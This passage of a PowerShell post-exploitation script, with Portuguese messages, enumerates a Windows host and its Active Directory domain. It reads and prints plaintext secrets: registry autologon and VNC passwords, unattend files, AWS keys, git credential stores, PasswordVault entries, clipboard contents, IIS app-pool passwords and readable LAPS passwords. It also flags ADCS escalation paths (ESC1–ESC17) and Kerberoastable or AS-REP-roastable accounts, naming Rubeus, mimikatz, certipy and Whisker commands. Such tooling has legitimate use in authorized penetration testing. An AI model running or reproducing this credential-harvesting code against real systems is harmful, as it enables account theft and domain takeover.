                W-Med "$($keys.Count) masterkey(s) em $($_.Name) — use SharpDPAPI ou mimikatz dpapi::masterkey"
            }
        }
    }

    W-Sub "SAM / SYSTEM / SECURITY — acessibilidade direta"
    @("C:\Windows\System32\config\SAM","C:\Windows\System32\config\SYSTEM","C:\Windows\System32\config\SECURITY",
      "C:\Windows\repair\SAM","C:\Windows\repair\system") | ForEach-Object {
        if (Test-Path $_) {
            W-High "Arquivo sensivel acessivel: $_"
        }
    }

    W-Sub "Unattend / Sysprep — senhas em texto claro"
    @("C:\unattend.xml","C:\Windows\Panther\Unattend.xml","C:\Windows\Panther\Unattended.xml",
      "C:\Windows\system32\sysprep\sysprep.xml","C:\Windows\system32\sysprep.inf",
      "C:\Windows\system32\sysprep\Panther\unattend.xml") | ForEach-Object {
        if (Test-Path $_) {
            W-Crit "Unattend/Sysprep encontrado: $_"
            $content = Get-Content $_ -ErrorAction SilentlyContinue
            $content | Where-Object { $_ -match "Password|UserPassword|AdministratorPassword|AutoLogon" } |
            ForEach-Object { W-Data $_ }
        }
    }

    W-Sub "Registro — senhas em texto claro"
    $regCreds = @(
        @{ Key="HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"; Values=@("DefaultPassword","AltDefaultPassword","DefaultUserName") },
        @{ Key="HKCU:\SOFTWARE\ORL\WinVNC3\Password";       Values=@("Password") },
        @{ Key="HKLM:\SOFTWARE\RealVNC\WinVNC4";            Values=@("Password") },
        @{ Key="HKLM:\SOFTWARE\TightVNC\Server";            Values=@("Password","PasswordViewOnly") },
        @{ Key="HKCU:\Software\SimonTatham\PuTTY\Sessions"; Values=@() }
    )
    foreach ($rc in $regCreds) {
        try {
            $item = Get-ItemProperty $rc.Key -ErrorAction Stop
            if ($rc.Values.Count -eq 0) {
                # PuTTY sessions
                Get-ChildItem $rc.Key -ErrorAction SilentlyContinue | ForEach-Object {
                    $sess = Get-ItemProperty $_.PSPath
                    if ($sess.HostName) {
                        W-High "PuTTY session: $($sess.HostName):$($sess.PortNumber) user=$($sess.UserName)"
                    }
                }
            } else {
                foreach ($v in $rc.Values) {
                    $val = $item.$v
                    if ($val) { W-Crit "Registro [$($rc.Key)] $v = $val" }
                }
            }
        } catch {}
    }

    W-Sub "SNMP Community Strings"
    try {
        $snmp = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities" -ErrorAction Stop
        $snmp.PSObject.Properties | Where-Object { $_.Name -notmatch "^PS" } |
        ForEach-Object { W-High "SNMP Community: $($_.Name) = $($_.Value)" }
    } catch {}

    W-Sub "Browsers — bases de credenciais"
    @(
        @{ N="Chrome";  P="$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data" },
        @{ N="Edge";    P="$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Login Data" },
        @{ N="Brave";   P="$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Login Data" },
        @{ N="Opera";   P="$env:APPDATA\Opera Software\Opera Stable\Login Data" }
    ) | ForEach-Object {
        if (Test-Path $_.P) {
            $sz = [math]::Round((Get-Item $_.P).Length/1KB,1)
            W-High "$($_.N) Login Data: $($_.P) ($sz KB) — use SharpChrome/HackBrowserData"
        }
    }
    Get-ChildItem "$env:APPDATA\Mozilla\Firefox\Profiles" -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        $lj = "$($_.FullName)\logins.json"
        if (Test-Path $lj) {
            try { $cnt = (Get-Content $lj | ConvertFrom-Json).logins.Count; W-High "Firefox: $cnt creds — $lj" }
            catch { W-Med "Firefox logins.json: $lj" }
        }
    }

    W-Sub "Cloud CLI — AWS / Azure / GCP"
    @(
        @{ P="$env:USERPROFILE\.aws\credentials";                              L="AWS credentials";  Sev="CRIT" },
        @{ P="$env:USERPROFILE\.azure\accessTokens.json";                      L="Azure tokens";     Sev="CRIT" },
        @{ P="$env:USERPROFILE\.azure\azureProfile.json";                      L="Azure profile";    Sev="HIGH" },
        @{ P="$env:APPDATA\gcloud\application_default_credentials.json";       L="GCP credentials";  Sev="CRIT" }
    ) | ForEach-Object {
        if (Test-Path $_.P) {
            if ($_.Sev -eq "CRIT") { W-Crit "$($_.L): $($_.P)" } else { W-High "$($_.L): $($_.P)" }
            if ($_.P -match "aws.credentials") {
                Get-Content $_.P | Where-Object { $_ -notmatch "^#" -and $_ -match "=" } |
                ForEach-Object { W-Data $_ }
            }
        }
    }
    Get-UserProfiles | ForEach-Object {
        $a = "$($_.FullName)\.aws\credentials"
        if (Test-Path $a) { W-Crit "AWS credentials (outro usuario): $a" }
    }

    W-Sub "Git — tokens e credential store"
    Get-UserProfiles | ForEach-Object {
        $userName = $_.Name
        $gc = "$($_.FullName)\.gitconfig"
        if (Test-Path $gc) {
            Get-Content $gc | Where-Object { $_ -match "token|password|url.*@|helper" } |
            ForEach-Object { W-High "Git config ($userName): $_" }
        }
        $gs = "$($_.FullName)\.git-credentials"
        if (Test-Path $gs) {
            W-Crit "Git credential store: $gs"
            Get-Content $gs | ForEach-Object { W-Data $_ }
        }
    }

    W-Sub "Chaves SSH privadas"
    Get-ChildItem "C:\Users\*\.ssh","C:\ProgramData\ssh" -Recurse -Force -File -ErrorAction SilentlyContinue |
        Where-Object { $_.Name -match "^id_|\.pem$|\.ppk$" -and $_.Name -notmatch "\.pub$" } |
        ForEach-Object { W-High "Chave SSH: $($_.FullName)" }

    W-Sub "IIS web.config — connection strings"
    Get-ChildItem "C:\inetpub" -Recurse -Depth 5 -Filter "web.config" | ForEach-Object {
        $filePath = $_.FullName
        try {
            # XmlReaderSettings com DTD desabilitado — previne XXE via web.config malicioso
            $xrs = New-Object System.Xml.XmlReaderSettings
            $xrs.DtdProcessing = [System.Xml.DtdProcessing]::Prohibit
            $xrs.XmlResolver   = $null
            $xdoc = New-Object System.Xml.XmlDocument
            $xdoc.XmlResolver = $null
            $xreader = [System.Xml.XmlReader]::Create($filePath, $xrs)
            $xdoc.Load($xreader); $xreader.Close()
            $xdoc.configuration.connectionStrings.add | Where-Object { $_.connectionString -match "password|pwd|uid=" } |
            ForEach-Object { W-Crit "web.config DB cred ($filePath): $($_.connectionString)" }
            $xdoc.configuration.appSettings.add | Where-Object { $_.key -match "pass|secret|token|key|api" -and $_.value } |
            ForEach-Object { W-High "web.config appSetting ($filePath): $($_.key) = $($_.value)" }
        } catch {}
    }

    W-Sub "Arquivos com senhas (Desktop + Documents)"
    @("$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents") | ForEach-Object {
        Get-ChildItem $_ -Recurse -Depth 3 -Include "*.txt","*.xml","*.ini","*.cfg","*.conf","*.ps1","*.bat" | ForEach-Object {
            try {
                $hits = Get-Content $_.FullName -TotalCount 200 |
                        Where-Object { $_ -match "password\s*=|passwd\s*=|secret\s*=|token\s*=|api.key\s*=" }
                if ($hits) {
                    W-High "Arquivo com creds: $($_.FullName)"
                    $hits | Select-Object -First 4 | ForEach-Object { W-Data $_ }
                }
            } catch {}
        }
    }

    W-Sub "WiFi — senhas em texto claro"
    Invoke-WiFiScan

    W-Sub "Kerberos tickets (klist)"
    try {
        $klistJob = Start-Job { klist 2>&1 }
        $klist = $klistJob | Wait-Job -Timeout 8 | Receive-Job -ErrorAction SilentlyContinue
        Remove-Job $klistJob -Force
        if ($klist -notmatch "No credentials|error") {
            $tickets = $klist | Where-Object { $_ -match "#\d|Server:|KerbTicket|Ticket Flags" }
            if ($tickets) {
                W-Info "Kerberos tickets ativos:"
                $tickets | ForEach-Object { W-Data $_ }
            }
        } else { W-Ok "Sem tickets Kerberos" }
        # Delegation tickets (unconstrained)
        if ($klist -match "forwardable") { W-High "Ticket FORWARDABLE detectado — possivel pass-the-ticket" }
    } catch { W-Info "klist nao disponivel: $_" }

    W-Sub "Clipboard — conteudo atual"
    try {
        $clip = Get-Clipboard -ErrorAction Stop
        if ($clip) {
            $charCount = ($clip -join "`n").Length
            W-Med "Clipboard tem conteudo ($charCount chars):"
            $clip | Select-Object -First 5 | ForEach-Object { W-Data $_ }
        } else { W-Ok "Clipboard vazio" }
    } catch { W-Info "Erro clipboard: $_" }

    W-Sub "UWP Credential Locker (PasswordVault)"
    try {
        $vault = New-Object Windows.Security.Credentials.PasswordVault
        $creds = $vault.RetrieveAll()
        if ($creds.Count -gt 0) {
            W-High "UWP PasswordVault: $($creds.Count) credencial(is):"
            $creds | ForEach-Object {
                $_.RetrievePassword()
                W-Data "Resource: $($_.Resource) | User: $($_.UserName) | Pass: $($_.Password)"
            }
        } else { W-Ok "UWP PasswordVault vazio" }
    } catch { W-Info "Erro PasswordVault: $_" }

    W-Sub "McAfee SiteList.xml (credenciais cifradas)"
    $sitelistPaths = @(
        "C:\Program Files (x86)\McAfee\Common Framework\SiteList.xml",
        "C:\Program Files\McAfee\Common Framework\SiteList.xml",
        "C:\Users\*\AppData\Roaming\McAfee\Common Framework\SiteList.xml"
    )
    Get-ChildItem $sitelistPaths -ErrorAction SilentlyContinue | ForEach-Object {
        W-Crit "McAfee SiteList.xml: $($_.FullName)"
        try {
            $xrs2 = New-Object System.Xml.XmlReaderSettings; $xrs2.DtdProcessing = [System.Xml.DtdProcessing]::Prohibit; $xrs2.XmlResolver = $null
            $sl = New-Object System.Xml.XmlDocument; $sl.XmlResolver = $null
            $xr2 = [System.Xml.XmlReader]::Create($_.FullName, $xrs2); $sl.Load($xr2); $xr2.Close()
            $sl.SiteLists.SiteList.HTTPSiteSecurity | Where-Object { $_.Enabled -eq "1" } | ForEach-Object {
                W-Data "Server: $($_.Server) | User: $($_.UserName) | Pass(enc): $($_.Password)"
            }
        } catch {}
        W-Data "Decriptar: python3 mcafee_sitelist_pwd_decrypt.py <hash>"
    }

    W-Sub "IIS AppCmd — App Pool credentials"
    $appcmdPaths = @("C:\Windows\System32\inetsrv\appcmd.exe")
    foreach ($ap in $appcmdPaths) {
        if (Test-Path $ap) {
            try {
                $pools = & $ap list apppool /processModel.userName:* /text:processModel.userName 2>&1
                $pools | Where-Object { $_ -match "\S" } | ForEach-Object {
                    $user = $_
                    $pass = & $ap list apppool "/processModel.userName:$user" /text:processModel.password 2>&1
                    W-Crit "IIS AppPool: $user / $pass"
                }
            } catch {}
        }
    }

    W-Sub "Arquivos .reg com senhas"
    try {
        Get-ChildItem "C:\Users\$env:USERNAME" -Recurse -Depth 4 -Include "*.reg" -ErrorAction SilentlyContinue |
        Select-Object -First 20 | ForEach-Object {
            $hits = Get-Content $_.FullName -ErrorAction SilentlyContinue |
                    Where-Object { $_ -match "password|passwd|pwd|secret" }
            if ($hits) {
                W-High "Arquivo .reg com credenciais: $($_.FullName)"
                $hits | Select-Object -First 3 | ForEach-Object { W-Data $_ }
            }
        }
    } catch {}

    W-Sub "Remote Desktop (RDP) — credenciais salvas"
    try {
        $rdpCreds = Get-ChildItem "HKCU:\Software\Microsoft\Terminal Server Client\Servers" -ErrorAction Stop
        $rdpCreds | ForEach-Object {
            $server = $_.PSChildName
            $user   = (Get-ItemProperty $_.PSPath).UsernameHint
            W-High "RDP credencial salva: $server (user: $user)"
        }
        $rdpDefault = (Get-ItemProperty "HKCU:\Software\Microsoft\Terminal Server Client\Default" -ErrorAction SilentlyContinue).MRU0
        if ($rdpDefault) { W-Info "Ultimo servidor RDP: $rdpDefault" }
    } catch { W-Ok "Sem credenciais RDP salvas" }

    W-Sub "Permissoes de escrita em chaves de registro sensiveis"
    $sensitiveKeys = @(
        "HKLM:\SYSTEM\CurrentControlSet\Services",
        "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
        "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options",
        "HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\Environment",
        "HKLM:\SOFTWARE\Policies\Microsoft\Windows\Installer"
    )
    foreach ($key in $sensitiveKeys) {
        try {
            $acl = Get-Acl $key -ErrorAction Stop
            foreach ($rule in $acl.Access) {
                if ($rule.IdentityReference -match "Users|Everyone|Authenticated|$([regex]::Escape($env:USERNAME))" -and
                    $rule.RegistryRights     -match "FullControl|SetValue|CreateSubKey|WriteKey") {
                    W-High "Registro gravavel: $key | $($rule.IdentityReference) -> $($rule.RegistryRights)"
                }
            }
        } catch {}
    }

    W-Sub "LAPS — DLL instalada"
    $lapsDll = @(
        "C:\Program Files\LAPS\CSE\AdmPwd.dll",
        "C:\Program Files (x86)\LAPS\CSE\AdmPwd.dll",
        "$env:SystemRoot\System32\AdmPwd.dll"
    )
    $lapsFound = $false
    foreach ($dll in $lapsDll) {
        if (Test-Path $dll) {
            $ver = (Get-Item $dll).VersionInfo.FileVersion
            W-Ok "LAPS instalado: $dll (v$ver)"
            $lapsFound = $true
        }
    }
    if (-not $lapsFound) { W-Med "LAPS (AdmPwd.dll) nao encontrado — LAPS pode nao estar deployado" }
}

# ─── MODULO: ADCS ────────────────────────────────────────────────────────────

function Invoke-ADCSChecks {
    W-Sec "ADCS — Active Directory Certificate Services (ESC1-ESC17)"

    if (-not (Test-Domain)) { W-Info "Nao esta em dominio — ADCS ignorado"; return }

    W-Sub "CAs no dominio"
    try {
        $configNC    = ([ADSI]"LDAP://RootDSE").configurationNamingContext[0]
        $caContainer = [ADSI]"LDAP://CN=Enrollment Services,CN=Public Key Services,CN=Services,$configNC"
        $cas = @($caContainer.Children)
        if ($cas.Count -eq 0) { W-Ok "Nenhuma CA encontrada"; return }
        $cas | ForEach-Object { W-Info "CA: $($_.Properties['name'][0]) @ $($_.Properties['dNSHostName'][0])" }
    } catch { W-Info "Erro ao enumerar CAs: $_"; return }

    # Templates — reutiliza $configNC e $caContainer já obtidos acima
    try {
        $tplContainer = [ADSI]"LDAP://CN=Certificate Templates,CN=Public Key Services,CN=Services,$configNC"
        $templates    = @($tplContainer.Children)
    } catch { W-Info "Erro templates: $_"; return }

    W-Sub "ESC1 — ENROLLEE_SUPPLIES_SUBJECT"
    $templates | ForEach-Object {
        $tName = $_.Properties["name"][0]
        $flag  = $_.Properties["msPKI-Certificate-Name-Flag"]
        $eku   = $_.Properties["pKIExtendedKeyUsage"] -join ', '
        $flagVal = try { [int64]$flag[0] } catch { $null }
        if ($flagVal -ne $null -and ($flagVal -band 0x1)) {
            W-Crit "ESC1: '$tName' permite SAN arbitrario | EKU: $eku"
        }
    }

    W-Sub "ESC2 — Any Purpose / sem EKU"
    $templates | ForEach-Object {
        $tName = $_.Properties["name"][0]
        $eku   = @($_.Properties["pKIExtendedKeyUsage"])
        if ($eku -contains "2.5.29.37.0" -or $eku.Count -eq 0) {
            W-High "ESC2: '$tName' Any Purpose EKU"
        }
    }

    W-Sub "ESC3 — Enrollment Agent"
    $templates | ForEach-Object {
        $tName = $_.Properties["name"][0]
        $eku   = @($_.Properties["pKIExtendedKeyUsage"])
        if ($eku -contains "1.3.6.1.4.1.311.20.2.1") {
            W-High "ESC3: '$tName' e Enrollment Agent"
        }
    }

    W-Sub "ESC4 — ACL fraca em template"
    $dangerIds = @("Everyone","Authenticated Users","Domain Users","BUILTIN\Users")
    $templates | ForEach-Object {
        $tpl = $_
        try {
            $tpl.ObjectSecurity.Access | Where-Object {
                $dangerIds -contains $_.IdentityReference.Value -and
                $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|WriteProperty"
            } | ForEach-Object {
                W-Crit "ESC4: '$($tpl.Properties['name'][0])' | $($_.IdentityReference) -> $($_.ActiveDirectoryRights)"
            }
        } catch {}
    }

    W-Sub "ESC5 — ACL fraca no objeto da CA no AD"
    # ESC5: GenericAll/WriteDACL/WriteOwner sobre o objeto CA no AD permite modificar templates e emitir certs arbitrarios
    @($caContainer.Children) | ForEach-Object {
        $ca = $_
        try {
            $ca.ObjectSecurity.Access | Where-Object {
                $dangerIds -contains $_.IdentityReference.Value -and
                $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner|GenericWrite"
            } | ForEach-Object {
                W-Crit "ESC5: objeto CA '$($ca.Properties['name'][0])' — $($_.IdentityReference) tem '$($_.ActiveDirectoryRights)' — controle total sobre a CA"
                W-Data "Ferramenta: Certify.exe cas  |  certipy ca -ca <nome> -add-officer <conta>"
            }
        } catch {}
    }

    W-Sub "ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 na CA"
    @($caContainer.Children) | ForEach-Object {
        $caName  = $_.Properties["name"][0]
        $eflag   = $_.Properties["msPKI-Enrollment-Flag"]
        $eflagVal = try { [int64]$eflag[0] } catch { $null }
        if ($eflagVal -ne $null -and ($eflagVal -band 0x40)) {
            W-Crit "ESC6: CA '$caName' tem EDITF_ATTRIBUTESUBJECTALTNAME2"
        }
    }

    W-Sub "ESC7 — ACL fraca na CA"
    @($caContainer.Children) | ForEach-Object {
        $ca = $_
        try {
            $ca.ObjectSecurity.Access | Where-Object {
                $dangerIds -contains $_.IdentityReference.Value -and
                $_.ActiveDirectoryRights -match "GenericAll|WriteDacl|WriteOwner"
            } | ForEach-Object { W-Crit "ESC7: CA '$($ca.Properties['name'][0])' | $($_.IdentityReference) -> $($_.ActiveDirectoryRights)" }
        } catch {}
    }

    W-Sub "ESC8 — Web Enrollment HTTP"
    $esc8Hosts = @($caContainer.Children) | Where-Object { $_.Properties["dNSHostName"][0] } |
                 ForEach-Object { $_.Properties["dNSHostName"][0] }
    if ($esc8Hosts) {
        # Disparar todas as requisicoes em paralelo (uma por CA) com timeout de 2s
        # Mapear job -> hostname antes de Wait-Job para preservar o nome apos Remove-Job
        $esc8JobMap = @{}
        $esc8Jobs = $esc8Hosts | ForEach-Object {
            $h = $_
            $j = Start-Job -ScriptBlock {
                param($host_)
                try {
                    $null = Invoke-WebRequest "http://$host_/certsrv/" -TimeoutSec 2 -UseBasicParsing -ErrorAction Stop
                    return $host_
                } catch { return $null }
            } -ArgumentList $h
            $esc8JobMap[$j.Id] = $h
            $j
        }
        $waitTimeout = [math]::Max(($esc8Hosts.Count * 2) + 2, 6)
        $esc8Jobs | Wait-Job -Timeout $waitTimeout | Out-Null
        $esc8Jobs | ForEach-Object {
            $jobId   = $_.Id
            $host_   = $esc8JobMap[$jobId]
            $result  = Receive-Job $_ -ErrorAction SilentlyContinue
            Remove-Job $_ -Force
            if ($result) { W-Crit "ESC8: Web Enrollment HTTP em http://$result/certsrv/ — vulneravel a NTLM relay" }
            else          { W-Ok  "ESC8: http://$host_/certsrv/ nao acessivel" }
        }
    }

    # Calcular $myIds uma vez — reutilizado em ESC9 e ESC16
    $myIds = try {
        $me = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        @($me.Name) + @($me.Groups | ForEach-Object { try { $_.Translate([System.Security.Principal.NTAccount]).Value } catch {} })
    } catch { @() }

    W-Sub "ESC9 — CT_FLAG_NO_SECURITY_EXTENSION (szOID_NTDS_CA_SECURITY_EXT desabilitada no template)"
    try {
        $templates | ForEach-Object {
            $tpl   = $_
            $tName = $tpl.Properties["name"][0]
            $nflag = $tpl.Properties["msPKI-Certificate-Name-Flag"]
            $nflagVal = try { [int64]$nflag[0] } catch { $null }
            # CT_FLAG_NO_SECURITY_EXTENSION = 0x80000 (bit 19)
            if ($nflagVal -ne $null -and ($nflagVal -band 0x80000)) {
                # Verificar se conta atual tem permissao de enrollment (Enroll = ExtendedRight 0x0100)
                $canEnroll = $tpl.ObjectSecurity.Access | Where-Object {
                    $myIds -contains $_.IdentityReference.Value -and
                    $_.ActiveDirectoryRights -match "ExtendedRight|GenericAll" -and
                    ($_.ObjectType -eq [guid]"0e10c968-78fb-11d2-90d4-00c04f79dc55" -or
                     $_.ObjectType -eq [guid]"00000000-0000-0000-0000-000000000000")
                }
                if ($canEnroll) {
                    W-High "ESC9: template '$tName' tem CT_FLAG_NO_SECURITY_EXTENSION e conta atual PODE enrollar — SID nao embutido no cert"
                } else {
                    W-Info "ESC9: template '$tName' tem CT_FLAG_NO_SECURITY_EXTENSION mas conta atual nao tem permissao de enrollment"
                }
            }
        }
    } catch { W-Info "ESC9: erro ao enumerar templates: $_" }

    W-Sub "ESC11 — CA sem IF_REQUIRESSL (certreq sobre HTTP sem TLS)"
    @($caContainer.Children) | ForEach-Object {
        $caName    = $_.Properties["name"][0]
        $caFlags   = $_.Properties["flags"]
        $caFlagVal = try { [int64]$caFlags[0] } catch { $null }
        # IF_REQUIRESSL = 0x20 — se ausente, certreq pode ser feito sobre HTTP sem TLS
        if ($caFlagVal -ne $null -and (($caFlagVal -band 0x20) -eq 0)) {
            W-High "ESC11: CA '$caName' nao tem IF_REQUIRESSL — relay de certreq HTTP possivel"
        }
    }

    W-Sub "ESC12 — Shell Access via SC_ONLINE_CERTIFICATE_STATUS_PROTOCOL"
    try {
        $ocspReg = "HKLM:\SYSTEM\CurrentControlSet\Services\OcspSvc\Parameters"
        $ocsp    = Get-ItemProperty $ocspReg -ErrorAction Stop
        if ($ocsp) {
            W-Med "ESC12: Servico OCSP configurado — verifique ACL em $ocspReg (WriteDACL pode dar EoP)"
            W-Data "Ferramenta: Certify.exe cas /showSCEP"
        }
    } catch { W-Ok "ESC12: OCSP nao configurado localmente" }

    W-Sub "ESC13 — OID Group Link (issuance policy com privileged group link)"
    try {
        $s = New-Object System.DirectoryServices.DirectorySearcher
        $s.SearchRoot = [ADSI]"LDAP://CN=OID,CN=Public Key Services,CN=Services,$configNC"
        $s.Filter = "(objectClass=msPKI-Enterprise-Oid)"
        $s.PropertiesToLoad.AddRange(@("displayName","msDS-OIDToGroupLink"))
        $esc13Col     = $null
        $esc13Results = @()
        try {
            $esc13Col     = $s.FindAll()
            $esc13Results = @($esc13Col)
        } finally {
            if ($esc13Col) { $esc13Col.Dispose() }
            $s.Dispose()
        }
        $esc13Results | ForEach-Object {
            $link = $_.Properties["msds-oidtogrouplink"]
            if ($link -and $link.Count -gt 0) {
                W-Crit "ESC13: OID '$($_.Properties['displayname'][0])' linkado ao grupo: $($link[0]) — emitir cert dessa policy = membro do grupo"
            }
        }
    } catch { W-Info "Erro ESC13: $_" }

    W-Sub "ESC15 — szOID_APPLICATION_CERT_POLICIES com EKU privilegiado"
    try {
        $templates | ForEach-Object {
            $tName = $_.Properties["name"][0]
            $raApp = $_.Properties["msPKI-RA-Application-Policies"]
            $eku   = $_.Properties["pKIExtendedKeyUsage"]
            # 1.3.6.1.5.5.7.3.2 = Client Auth EKU
            if ($raApp -and ("$raApp" -match "1\.3\.6\.1\.5\.5\.7\.3\.2") -and $eku -and ("$eku" -match "1\.3\.6\.1\.5\.5\.7\.3\.2")) {
                W-High "ESC15: template '$tName' usa szOID_APPLICATION_CERT_POLICIES com Client Auth — pode permitir SAN arbitrario em versoes antigas"
            }
        }
    } catch { W-Info "Erro ESC15: $_" }

    W-Sub "ESC10 — StrongCertificateBindingEnforcement"
    try {
        $v = (Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\Kdc" -Name "StrongCertificateBindingEnforcement" -ErrorAction Stop).StrongCertificateBindingEnforcement
        if ($v -eq 0) { W-High "ESC10: =0 — mapeamento fraco ativo no KDC" }
        else          { W-Ok "ESC10: =$v" }
    } catch { W-Med "ESC10: StrongCertificateBindingEnforcement nao definido (modo compatibilidade)" }

    W-Sub "ESC14 / Shadow Credentials — msDS-KeyCredentialLink"
    W-Info "Use BloodHound para encontrar Write sobre msDS-KeyCredentialLink"
    W-Data "Ferramenta: Whisker.exe add /target:<usuario>"

    W-Sub "ESC16 — szOID_NTDS_CA_SECURITY_EXT desabilitada"
    # Reutiliza $myIds calculado no ESC9 (ja definido acima)
    @($caContainer.Children) | ForEach-Object {
        $ca     = $_
        $caName = $ca.Properties["name"][0]
        $rap    = $ca.Properties["msPKI-RA-Application-Policies"]
        if ($rap -and ("$rap" -match "1\.3\.6\.1\.4\.1\.311\.25\.2")) {
            # Verificar se conta atual tem permissao de Request na CA (Enroll = 0x0100 no objeto CA)
            $canRequest = try {
                $ca.ObjectSecurity.Access | Where-Object {
                    $myIds -contains $_.IdentityReference.Value -and
                    $_.ActiveDirectoryRights -match "ExtendedRight|GenericAll"
                }
            } catch { $null }
            if ($canRequest) {
                W-Crit "ESC16: CA '$caName' desabilitou szOID_NTDS_CA_SECURITY_EXT e conta atual pode solicitar certs"
            } else {
                W-Info "ESC16: CA '$caName' desabilitou szOID_NTDS_CA_SECURITY_EXT mas conta atual sem permissao de request"
            }
        }
    }

    W-Sub "ESC17 — WSUS HTTP + ADCS"
    try {
        $ws = (Get-ItemProperty "HKLM:\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate" -Name "WUServer" -ErrorAction Stop).WUServer
        if ($ws -match "^http://") { W-Crit "ESC17: WSUS HTTP: $ws — MITM + ADCS escalation" }
        elseif ($ws)               { W-Ok  "ESC17: WSUS HTTPS: $ws" }
        else                       { W-Ok  "ESC17: WSUS nao configurado" }
    } catch { W-Ok "ESC17: WSUS nao configurado" }
}

# ─── MODULO: AD ──────────────────────────────────────────────────────────────

function Invoke-ADChecks {
    W-Sec "ACTIVE DIRECTORY — Enumeracao"

    if (-not (Test-Domain)) { W-Info "Nao esta em dominio — AD ignorado"; return }

    $domain   = [System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()
    $domainDN = "DC=" + ($domain.Name -replace "\.",",DC=")
    W-Info "Dominio: $($domain.Name) | DN: $domainDN"

    # Calcular $myIds uma vez — reutilizado em ACLs AD, GPO Write e outros checks
    $myIds = try {
        $me = [System.Security.Principal.WindowsIdentity]::GetCurrent()
        @($me.Name) + @($me.Groups | ForEach-Object { try { $_.Translate([System.Security.Principal.NTAccount]).Value } catch {} })
    } catch { @() }

    function LDAP-Search {
        param([string]$Filter, [string[]]$Props, [int]$PageSize=500)
        $s = New-Object System.DirectoryServices.DirectorySearcher
        $s.SearchRoot = [ADSI]"LDAP://$domainDN"
        $s.Filter     = $Filter
        $s.PageSize   = $PageSize
        if ($Props) { $Props | ForEach-Object { $s.PropertiesToLoad.Add($_) | Out-Null } }
        $col = $s.FindAll()
        # Materializar em array para liberar a conexao LDAP/COM imediatamente
        $results = @($col)
        $col.Dispose()
        return $results
    }

    W-Sub "Informacoes do dominio"
    try {
        $dom = [ADSI]"LDAP://$domainDN"
        W-Info "DC Atual     : $($domain.PdcRoleOwner)"
        W-Info "Forest       : $($domain.Forest)"
        W-Info "Nivel func.  : $($domain.DomainModeLevel)"
        $domProps = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters" -ErrorAction SilentlyContinue
        if ($domProps.SignSecureChannel -eq 0) {
            W-High "SignSecureChannel=0 — LDAP signing pode nao ser obrigatorio (NTLM relay possivel)"
        }
    } catch { W-Info "Erro info dominio: $_" }

    W-Sub "LAPS — leitura de ms-MCS-AdmPwd"
    try {
        $rs = LDAP-Search "(objectCategory=computer)" @("name","ms-MCS-AdmPwd","ms-MCS-AdmPwdExpirationTime")
        $laps = 0; $read = 0
        foreach ($r in $rs) {
            $pwd = $r.Properties["ms-mcs-admpwd"]
            if ($pwd -and $pwd.Count -gt 0 -and $pwd[0] -ne "") {
                $read++
                W-Crit "LAPS: '$($r.Properties['name'][0])' senha legivel: $($pwd[0])"
            } else { $laps++ }
        }
        if ($read -eq 0) { W-Ok "LAPS: $laps PC(s) com LAPS, nenhuma senha legivel" }
    } catch { W-Info "Erro LAPS: $_" }

    W-Sub "gMSA — Group Managed Service Accounts"
    try {
        $rs = LDAP-Search "(objectClass=msDS-GroupManagedServiceAccount)" @("sAMAccountName")
        if ($rs.Count -gt 0) {
            W-Info "$($rs.Count) gMSA(s):"
            foreach ($r in $rs) {
                $n = $r.Properties["samaccountname"][0]
                W-Data $n
                try {
                    $g = Get-ADServiceAccount $n -Properties "msDS-ManagedPassword" -ErrorAction Stop
                    if ($g."msDS-ManagedPassword") { W-Crit "gMSA senha legivel: $n!" }
                } catch {}
            }
        } else { W-Ok "Nenhuma gMSA" }
    } catch { W-Info "Erro gMSA: $_" }

    W-Sub "Kerberoastable — usuarios com SPN"
    try {
        $rs = LDAP-Search "(&(objectCategory=user)(servicePrincipalName=*)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))" @("sAMAccountName","servicePrincipalName","adminCount")
        if ($rs.Count -gt 0) {
            W-High "$($rs.Count) conta(s) Kerberoastable:"
            foreach ($r in $rs) {
                $n = $r.Properties["samaccountname"][0]
                $a = if ($r.Properties["admincount"].Count -gt 0) { $r.Properties["admincount"][0] } else { 0 }
                $s = $r.Properties["serviceprincipalname"] -join " | "
                $sev = if ($a -eq 1) { "CRIT" } else { "HIGH" }
                $msg = "  $n (adminCount=$a) SPNs: $s"
                if ($sev -eq "CRIT") { W-Crit $msg } else { W-High $msg }
            }
            W-Data "Ferramenta: Rubeus.exe kerberoast /nowrap"
        } else { W-Ok "Nenhuma conta Kerberoastable" }
    } catch { W-Info "Erro Kerberoast: $_" }

    W-Sub "AS-REP Roastable — sem pre-autenticacao"
    try {
        $rs = LDAP-Search "(&(objectCategory=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))" @("sAMAccountName")
        if ($rs.Count -gt 0) {
            W-High "$($rs.Count) conta(s) AS-REP Roastable:"
            $rs | ForEach-Object { W-High "  $($_.Properties['samaccountname'][0])" }
            W-Data "Ferramenta: Rubeus.exe asreproast /nowrap"
        } else { W-Ok "Nenhuma conta AS-REP Roastable" }
    } catch { W-Info "Erro AS-REP: $_" }

    W-Sub "AdminSDHolder — adminCount=1"
    try {
        $rs = LDAP-Search "(&(objectCategory=user)(adminCount=1)(!(userAccountControl:1.2.840.113556.1.4.803:=2)))" @("sAMAccountName")
        W-Info "$($rs.Count) conta(s) protegidas pelo AdminSDHolder:"
        $rs | ForEach-Object { W-Data $_.Properties["samaccountname"][0] }
    } catch { W-Info "Erro AdminSDHolder: $_" }

    W-Sub "Contas com senha nao expirante"
    try {
